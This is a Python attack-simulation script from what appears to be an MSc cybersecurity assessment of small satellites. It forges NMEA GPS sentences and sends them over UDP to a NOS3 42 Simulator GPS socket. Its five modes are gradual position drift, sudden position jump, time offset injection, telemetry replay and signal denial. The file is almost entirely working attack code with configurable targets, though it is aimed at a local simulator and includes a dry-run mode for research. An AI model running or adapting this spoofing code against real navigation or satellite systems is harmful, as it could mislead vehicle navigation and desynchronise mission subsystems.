#!/usr/bin/env python3
"""
GPS Spoofing & Telemetry Replay Attack Simulation for NOS3
==========================================================

Simulates GPS-data manipulation attacks against a small-satellite mission
running in NASA's NOS3 environment.  The script targets either:

  • the **42 Simulator** GPS hardware-model socket interface, or
  • the **telemetry replay** path (capture → modify → re-inject)

Attack modes
------------
1. gradual_drift – slowly shift reported lat/lon to mislead navigation
2. sudden_jump   – abruptly teleport the reported position
3. time_spoof    – inject incorrect GPS time to desynchronise subsystems
4. replay        – capture legitimate telemetry and replay it later
5. signal_loss   – simulate GPS signal denial (stop sending fixes)

All modes support --dry-run for safe demonstration without a live NOS3
instance.

Usage
-----
    python3 gps-spoofing.py --mode gradual_drift --duration 60 --dry-run
    python3 gps-spoofing.py --mode sudden_jump --lat 51.4545 --lon -2.5879
    python3 gps-spoofing.py --mode replay --capture-file captured_tlm.bin
    python3 gps-spoofing.py --config ../configs/nos3-config.yaml

Author : Shrivatsa Deshpande
Project: MSc Cyber Security – Cybersecurity Assessment of Small Satellites
"""

from __future__ import annotations

import argparse
import json
import logging
import math
import os
import random
import socket
import struct
import sys
import time
try:
    import yaml
except ImportError:
    yaml = None
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone, timedelta
from enum import Enum
from pathlib import Path
from typing import Optional

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Default NOS3 / 42 Simulator network settings
DEFAULT_GPS_HOST = "127.0.0.1"
DEFAULT_GPS_PORT = 4221         # 42 Simulator GPS model interface
DEFAULT_TLM_HOST = "127.0.0.1"
DEFAULT_TLM_PORT = 5011         # COSMOS telemetry port

# Reference position – International Space Station typical LEO coordinates
# Used as the "true" baseline position before spoofing
REF_LATITUDE = 51.4545          # Bristol, UK (ground-test reference)
REF_LONGITUDE = -2.5879
REF_ALTITUDE = 400000.0         # 400 km LEO altitude (metres)

LOG_FMT = "%(asctime)s | %(levelname)-8s | %(message)s"
LOG_DATE = "%Y-%m-%dT%H:%M:%S"


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------

class SpoofMode(str, Enum):
    GRADUAL_DRIFT = "gradual_drift"
    SUDDEN_JUMP = "sudden_jump"
    TIME_SPOOF = "time_spoof"
    REPLAY = "replay"
    SIGNAL_LOSS = "signal_loss"


@dataclass
class GPSFix:
    """Represents a single GPS position/time fix."""
    timestamp: str
    latitude: float
    longitude: float
    altitude: float          # metres
    speed_knots: float = 0.0
    course_deg: float = 0.0
    num_satellites: int = 12
    hdop: float = 0.9        # horizontal dilution of precision
    fix_quality: int = 1     # 1 = GPS fix, 0 = invalid

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class SpoofEvent:
    """Structured record of a single spoofing action."""
    timestamp: str
    mode: str
    spoofed_fix: dict
    true_fix: dict
    delta_lat: float
    delta_lon: float
    delta_alt: float
    delta_time_s: float
    drift_rate_m_per_s: float
    nmea_sentence: str
    transmitted: bool
    notes: str = ""

    def to_dict(self) -> dict:
        return asdict(self)


# ---------------------------------------------------------------------------
# NMEA Sentence Generator
# ---------------------------------------------------------------------------

class NMEAGenerator:
    """Generates standard NMEA-0183 sentences with controlled error injection."""

    @staticmethod
    def _parse_timestamp(ts: str) -> datetime:
        """Robustly parse an ISO timestamp that may have Z, +00:00, or both."""
        # Remove trailing Z if present (fromisoformat handles +00:00)
        clean = ts.rstrip("Z")
        if "+" not in clean and "T" in clean:
            clean += "+00:00"
        return datetime.fromisoformat(clean)

    @staticmethod
    def _nmea_checksum(sentence: str) -> str:
        """Compute XOR checksum for an NMEA sentence (between $ and *)."""
        cs = 0
        for ch in sentence:
            cs ^= ord(ch)
        return f"{cs:02X}"

    @staticmethod
    def _decimal_to_nmea_lat(dec_deg: float) -> tuple[str, str]:
        """Convert decimal degrees to NMEA latitude format (ddmm.mmmm, N/S)."""
        hemisphere = "N" if dec_deg >= 0 else "S"
        dec_deg = abs(dec_deg)
        degrees = int(dec_deg)
        minutes = (dec_deg - degrees) * 60
        return f"{degrees:02d}{minutes:07.4f}", hemisphere

    @staticmethod
    def _decimal_to_nmea_lon(dec_deg: float) -> tuple[str, str]:
        """Convert decimal degrees to NMEA longitude format (dddmm.mmmm, E/W)."""
        hemisphere = "E" if dec_deg >= 0 else "W"
        dec_deg = abs(dec_deg)
        degrees = int(dec_deg)
        minutes = (dec_deg - degrees) * 60
        return f"{degrees:03d}{minutes:07.4f}", hemisphere

    @classmethod
    def gga(cls, fix: GPSFix) -> str:
        """Generate a $GPGGA sentence."""
        dt = cls._parse_timestamp(fix.timestamp)
        time_str = dt.strftime("%H%M%S.00")
        lat_str, lat_dir = cls._decimal_to_nmea_lat(fix.latitude)
        lon_str, lon_dir = cls._decimal_to_nmea_lon(fix.longitude)
        alt_m = fix.altitude

        body = (
            f"GPGGA,{time_str},{lat_str},{lat_dir},{lon_str},{lon_dir},"
            f"{fix.fix_quality},{fix.num_satellites:02d},{fix.hdop:.1f},"
            f"{alt_m:.1f},M,0.0,M,,"
        )
        cs = cls._nmea_checksum(body)
        return f"${body}*{cs}"

    @classmethod
    def rmc(cls, fix: GPSFix) -> str:
        """Generate a $GPRMC sentence."""
        dt = cls._parse_timestamp(fix.timestamp)
        time_str = dt.strftime("%H%M%S.00")
        date_str = dt.strftime("%d%m%y")
        lat_str, lat_dir = cls._decimal_to_nmea_lat(fix.latitude)
        lon_str, lon_dir = cls._decimal_to_nmea_lon(fix.longitude)
        status = "A" if fix.fix_quality > 0 else "V"

        body = (
            f"GPRMC,{time_str},{status},{lat_str},{lat_dir},{lon_str},{lon_dir},"
            f"{fix.speed_knots:.1f},{fix.course_deg:.1f},{date_str},,,"
        )
        cs = cls._nmea_checksum(body)
        return f"${body}*{cs}"

    @classmethod
    def gsv(cls, fix: GPSFix) -> str:
        """Generate a simplified $GPGSV sentence (satellite-in-view summary)."""
        body = f"GPGSV,1,1,{fix.num_satellites:02d}"
        # Add a few satellite entries for realism
        for prn in range(1, min(fix.num_satellites + 1, 5)):
            elev = random.randint(10, 80)
            azim = random.randint(0, 359)
            snr = random.randint(20, 50)
            body += f",{prn:02d},{elev:02d},{azim:03d},{snr:02d}"
        cs = cls._nmea_checksum(body)
        return f"${body}*{cs}"


# ---------------------------------------------------------------------------
# Attack Logger
# ---------------------------------------------------------------------------

class SpoofLogger:
    """Writes structured JSON-lines logs for GPS spoofing events."""

    def __init__(self, log_dir: Path, run_id: str):
        self.log_dir = log_dir
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.run_id = run_id
        self.log_path = self.log_dir / f"gps_spoof_{run_id}.jsonl"
        self.events: list[SpoofEvent] = []
        self._fh = open(self.log_path, "w", encoding="utf-8")

    def record(self, event: SpoofEvent) -> None:
        self.events.append(event)
        self._fh.write(json.dumps(event.to_dict()) + "\n")
        self._fh.flush()

    def summary(self) -> dict:
        total = len(self.events)
        transmitted = sum(1 for e in self.events if e.transmitted)
        max_drift = max((abs(e.delta_lat) + abs(e.delta_lon) for e in self.events), default=0)
        avg_drift_rate = 0.0
        if total:
            avg_drift_rate = sum(e.drift_rate_m_per_s for e in self.events) / total
        return {
            "run_id": self.run_id,
            "total_events": total,
            "transmitted": transmitted,
            "max_position_delta_deg": round(max_drift, 6),
            "avg_drift_rate_m_per_s": round(avg_drift_rate, 3),
        }

    def close(self) -> None:
        summary = self.summary()
        self._fh.write(json.dumps({"_summary": summary}) + "\n")
        self._fh.close()
        logging.info("Spoof log written to %s", self.log_path)
        logging.info("Summary: %s", json.dumps(summary, indent=2))


# ---------------------------------------------------------------------------
# GPS Spoofing Attack
# ---------------------------------------------------------------------------

class GPSSpoofingAttack:
    """Orchestrates GPS spoofing scenarios against NOS3."""

    def __init__(
        self,
        gps_host: str = DEFAULT_GPS_HOST,
        gps_port: int = DEFAULT_GPS_PORT,
        tlm_host: str = DEFAULT_TLM_HOST,
        tlm_port: int = DEFAULT_TLM_PORT,
        ref_lat: float = REF_LATITUDE,
        ref_lon: float = REF_LONGITUDE,
        ref_alt: float = REF_ALTITUDE,
        dry_run: bool = True,
        log_dir: Path = Path("../logs"),
    ):
        self.gps_host = gps_host
        self.gps_port = gps_port
        self.tlm_host = tlm_host
        self.tlm_port = tlm_port
        self.ref_lat = ref_lat
        self.ref_lon = ref_lon
        self.ref_alt = ref_alt
        self.dry_run = dry_run
        self.nmea = NMEAGenerator()

        run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        self.logger = SpoofLogger(log_dir, run_id)

        self._sock: Optional[socket.socket] = None
        if not self.dry_run:
            self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._sock.settimeout(2.0)

    # ---- helpers ----

    def _true_fix(self, now: datetime) -> GPSFix:
        """Generate the 'true' (unspoofed) GPS fix."""
        return GPSFix(
            timestamp=now.isoformat() + "Z",
            latitude=self.ref_lat,
            longitude=self.ref_lon,
            altitude=self.ref_alt,
        )

    def _haversine_m(self, lat1: float, lon1: float, lat2: float, lon2: float) -> float:
        """Great-circle distance in metres."""
        R = 6_371_000
        phi1, phi2 = math.radians(lat1), math.radians(lat2)
        dphi = math.radians(lat2 - lat1)
        dlam = math.radians(lon2 - lon1)
        a = math.sin(dphi / 2) ** 2 + math.cos(phi1) * math.cos(phi2) * math.sin(dlam / 2) ** 2
        return R * 2 * math.atan2(math.sqrt(a), math.sqrt(1 - a))

    def _transmit_nmea(self, sentence: str) -> bool:
        """Send an NMEA sentence to the GPS model socket."""
        if self.dry_run:
            logging.info("[DRY-RUN] NMEA: %s", sentence)
            return False
        try:
            self._sock.sendto(sentence.encode("ascii") + b"\r\n", (self.gps_host, self.gps_port))
            logging.info("[SENT] NMEA → %s:%d", self.gps_host, self.gps_port)
            return True
        except OSError as exc:
            logging.warning("Send failed: %s", exc)
            return False

    def _record_event(
        self,
        mode: SpoofMode,
        spoofed: GPSFix,
        true: GPSFix,
        nmea: str,
        transmitted: bool,
        dt_s: float = 0.0,
        notes: str = "",
    ) -> None:
        delta_lat = spoofed.latitude - true.latitude
        delta_lon = spoofed.longitude - true.longitude
        delta_alt = spoofed.altitude - true.altitude
        dist_m = self._haversine_m(true.latitude, true.longitude, spoofed.latitude, spoofed.longitude)
        drift_rate = dist_m / max(dt_s, 1.0)

        event = SpoofEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            mode=mode.value,
            spoofed_fix=spoofed.to_dict(),
            true_fix=true.to_dict(),
            delta_lat=round(delta_lat, 6),
            delta_lon=round(delta_lon, 6),
            delta_alt=round(delta_alt, 2),
            delta_time_s=round(dt_s, 2),
            drift_rate_m_per_s=round(drift_rate, 3),
            nmea_sentence=nmea,
            transmitted=transmitted,
            notes=notes,
        )
        self.logger.record(event)

    # ---- attack scenarios ----

    def gradual_drift(self, duration_s: float = 60.0, drift_rate_deg_per_s: float = 0.00001,
                      heading_deg: float = 45.0, interval_s: float = 1.0) -> None:
        """Slowly drift reported position along a bearing."""
        logging.info("=== Gradual Drift: duration=%.0fs, rate=%.6f°/s, heading=%.0f° ===",
                     duration_s, drift_rate_deg_per_s, heading_deg)

        heading_rad = math.radians(heading_deg)
        dlat_per_s = drift_rate_deg_per_s * math.cos(heading_rad)
        dlon_per_s = drift_rate_deg_per_s * math.sin(heading_rad)

        t_start = time.monotonic()
        step = 0
        while (elapsed := time.monotonic() - t_start) < duration_s:
            now = datetime.now(timezone.utc)
            true = self._true_fix(now)

            spoofed = GPSFix(
                timestamp=now.isoformat() + "Z",
                latitude=self.ref_lat + dlat_per_s * elapsed,
                longitude=self.ref_lon + dlon_per_s * elapsed,
                altitude=self.ref_alt,
                num_satellites=random.randint(8, 14),
                hdop=round(random.uniform(0.7, 1.5), 1),
            )

            gga = self.nmea.gga(spoofed)
            rmc = self.nmea.rmc(spoofed)

            tx1 = self._transmit_nmea(gga)
            tx2 = self._transmit_nmea(rmc)

            self._record_event(SpoofMode.GRADUAL_DRIFT, spoofed, true, gga, tx1 or tx2,
                               dt_s=elapsed, notes=f"step {step}")
            step += 1
            time.sleep(interval_s)

    def sudden_jump(self, target_lat: float, target_lon: float,
                    target_alt: Optional[float] = None) -> None:
        """Abruptly change the reported position."""
        logging.info("=== Sudden Jump: → (%.4f, %.4f) ===", target_lat, target_lon)

        now = datetime.now(timezone.utc)
        true = self._true_fix(now)

        spoofed = GPSFix(
            timestamp=now.isoformat() + "Z",
            latitude=target_lat,
            longitude=target_lon,
            altitude=target_alt if target_alt is not None else self.ref_alt,
        )

        gga = self.nmea.gga(spoofed)
        rmc = self.nmea.rmc(spoofed)

        tx1 = self._transmit_nmea(gga)
        tx2 = self._transmit_nmea(rmc)

        self._record_event(SpoofMode.SUDDEN_JUMP, spoofed, true, gga, tx1 or tx2,
                           notes="abrupt position change")

    def time_spoof(self, offset_seconds: float = 3600.0, duration_s: float = 30.0,
                   interval_s: float = 1.0) -> None:
        """Inject GPS fixes with incorrect timestamps."""
        logging.info("=== Time Spoofing: offset=%.0fs, duration=%.0fs ===", offset_seconds, duration_s)

        t_start = time.monotonic()
        step = 0
        while (elapsed := time.monotonic() - t_start) < duration_s:
            now = datetime.now(timezone.utc)
            true = self._true_fix(now)

            spoofed_time = now + timedelta(seconds=offset_seconds)
            spoofed = GPSFix(
                timestamp=spoofed_time.isoformat() + "Z",
                latitude=self.ref_lat,
                longitude=self.ref_lon,
                altitude=self.ref_alt,
            )

            gga = self.nmea.gga(spoofed)
            tx = self._transmit_nmea(gga)

            self._record_event(SpoofMode.TIME_SPOOF, spoofed, true, gga, tx,
                               dt_s=offset_seconds, notes=f"time offset +{offset_seconds}s, step {step}")
            step += 1
            time.sleep(interval_s)

    def replay_attack(self, capture_file: Optional[str] = None, duration_s: float = 30.0,
                      interval_s: float = 1.0) -> None:
        """Capture or replay telemetry data."""
        logging.info("=== Telemetry Replay Attack ===")

        if capture_file and Path(capture_file).exists():
            # Replay from file
            logging.info("Replaying from %s", capture_file)
            with open(capture_file, "r", encoding="utf-8") as f:
                sentences = [line.strip() for line in f if line.startswith("$")]
            for i, sentence in enumerate(sentences):
                now = datetime.now(timezone.utc)
                true = self._true_fix(now)
                tx = self._transmit_nmea(sentence)
                self._record_event(SpoofMode.REPLAY, true, true, sentence, tx,
                                   notes=f"replayed sentence {i+1}/{len(sentences)}")
                time.sleep(interval_s)
        else:
            # Generate "captured" telemetry and replay with stale timestamps
            logging.info("Generating synthetic replay data (no capture file)")
            captured_fixes = []
            # First pass: "capture" several fixes
            for i in range(10):
                now = datetime.now(timezone.utc)
                fix = self._true_fix(now)
                fix.num_satellites = random.randint(10, 14)
                captured_fixes.append(fix)
                time.sleep(0.1)

            logging.info("Captured %d fixes; replaying after delay...", len(captured_fixes))
            time.sleep(2.0)

            # Second pass: replay stale data
            for i, fix in enumerate(captured_fixes):
                now = datetime.now(timezone.utc)
                true = self._true_fix(now)
                gga = self.nmea.gga(fix)  # stale timestamp
                tx = self._transmit_nmea(gga)
                self._record_event(SpoofMode.REPLAY, fix, true, gga, tx,
                                   notes=f"replayed stale fix {i+1}/{len(captured_fixes)}")
                time.sleep(interval_s)

    def signal_loss(self, duration_s: float = 30.0, interval_s: float = 1.0) -> None:
        """Simulate GPS signal denial — send invalid (no-fix) NMEA sentences."""
        logging.info("=== Signal Loss / Denial: duration=%.0fs ===", duration_s)

        t_start = time.monotonic()
        step = 0
        while (elapsed := time.monotonic() - t_start) < duration_s:
            now = datetime.now(timezone.utc)
            true = self._true_fix(now)

            no_fix = GPSFix(
                timestamp=now.isoformat() + "Z",
                latitude=0.0,
                longitude=0.0,
                altitude=0.0,
                fix_quality=0,
                num_satellites=0,
                hdop=99.9,
            )

            gga = self.nmea.gga(no_fix)
            tx = self._transmit_nmea(gga)

            self._record_event(SpoofMode.SIGNAL_LOSS, no_fix, true, gga, tx,
                               notes=f"signal denial step {step}")
            step += 1
            time.sleep(interval_s)

    # ---- lifecycle ----

    def close(self) -> None:
        self.logger.close()
        if self._sock:
            self._sock.close()


# ---------------------------------------------------------------------------
# Configuration loader
# ---------------------------------------------------------------------------

def load_config(config_path: str) -> dict:
    """Load configuration from YAML."""
    if yaml is None:
        logging.warning("PyYAML not installed — cannot load config file. Using defaults.")
        return {}
    path = Path(config_path)
    if not path.exists():
        logging.warning("Config file not found: %s — using defaults", config_path)
        return {}
    with open(path, "r", encoding="utf-8") as f:
        cfg = yaml.safe_load(f) or {}
    logging.info("Loaded configuration from %s", config_path)
    return cfg


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="GPS Spoofing & Telemetry Replay Attack — NOS3 Simulation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--mode", type=str, default="gradual_drift",
                    choices=[m.value for m in SpoofMode],
                    help="Spoofing mode (default: gradual_drift)")
    p.add_argument("--duration", type=float, default=60.0,
                    help="Attack duration in seconds")
    p.add_argument("--interval", type=float, default=1.0,
                    help="Inter-fix interval in seconds")
    p.add_argument("--drift-rate", type=float, default=0.00001,
                    help="Drift rate in degrees/second (gradual_drift)")
    p.add_argument("--heading", type=float, default=45.0,
                    help="Drift heading in degrees (gradual_drift)")
    p.add_argument("--lat", type=float, default=0.0,
                    help="Target latitude (sudden_jump)")
    p.add_argument("--lon", type=float, default=0.0,
                    help="Target longitude (sudden_jump)")
    p.add_argument("--time-offset", type=float, default=3600.0,
                    help="Time offset in seconds (time_spoof)")
    p.add_argument("--capture-file", type=str, default=None,
                    help="Path to captured telemetry for replay")
    p.add_argument("--gps-host", type=str, default=DEFAULT_GPS_HOST,
                    help="42 Simulator GPS host")
    p.add_argument("--gps-port", type=int, default=DEFAULT_GPS_PORT,
                    help="42 Simulator GPS port")
    p.add_argument("--config", type=str, default=None,
                    help="Path to YAML config file")
    p.add_argument("--dry-run", action="store_true",
                    help="Generate spoofed data but do not transmit")
    p.add_argument("--log-dir", type=str, default=None,
                    help="Directory for attack logs")
    p.add_argument("-v", "--verbose", action="store_true",
                    help="Enable debug-level logging")
    return p.parse_args()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    args = parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format=LOG_FMT,
        datefmt=LOG_DATE,
    )

    cfg = {}
    if args.config:
        cfg = load_config(args.config)

    gps_cfg = cfg.get("gps_spoofing", {})
    net_cfg = cfg.get("nos3_network", {})

    gps_host = net_cfg.get("gps_sim_host", args.gps_host)
    gps_port = net_cfg.get("gps_sim_port", args.gps_port)
    log_dir = Path(args.log_dir or gps_cfg.get("log_dir", "../logs"))

    ref_lat = gps_cfg.get("ref_latitude", REF_LATITUDE)
    ref_lon = gps_cfg.get("ref_longitude", REF_LONGITUDE)
    ref_alt = gps_cfg.get("ref_altitude", REF_ALTITUDE)

    attack = GPSSpoofingAttack(
        gps_host=gps_host,
        gps_port=gps_port,
        ref_lat=ref_lat,
        ref_lon=ref_lon,
        ref_alt=ref_alt,
        dry_run=args.dry_run,
        log_dir=log_dir,
    )

    logging.info("=" * 60)
    logging.info("GPS SPOOFING ATTACK SIMULATION")
    logging.info("Target : %s:%d", gps_host, gps_port)
    logging.info("Mode   : %s", args.mode)
    logging.info("Dry-run: %s", args.dry_run)
    logging.info("Ref pos: (%.4f, %.4f, %.0fm)", ref_lat, ref_lon, ref_alt)
    logging.info("=" * 60)

    try:
        if args.mode == SpoofMode.GRADUAL_DRIFT.value:
            attack.gradual_drift(
                duration_s=args.duration,
                drift_rate_deg_per_s=args.drift_rate,
                heading_deg=args.heading,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.SUDDEN_JUMP.value:
            attack.sudden_jump(args.lat, args.lon)
        elif args.mode == SpoofMode.TIME_SPOOF.value:
            attack.time_spoof(
                offset_seconds=args.time_offset,
                duration_s=args.duration,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.REPLAY.value:
            attack.replay_attack(
                capture_file=args.capture_file,
                duration_s=args.duration,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.SIGNAL_LOSS.value:
            attack.signal_loss(
                duration_s=args.duration,
                interval_s=args.interval,
            )
    except KeyboardInterrupt:
        logging.info("Attack interrupted by user")
    finally:
        attack.close()


if __name__ == "__main__":
    main()
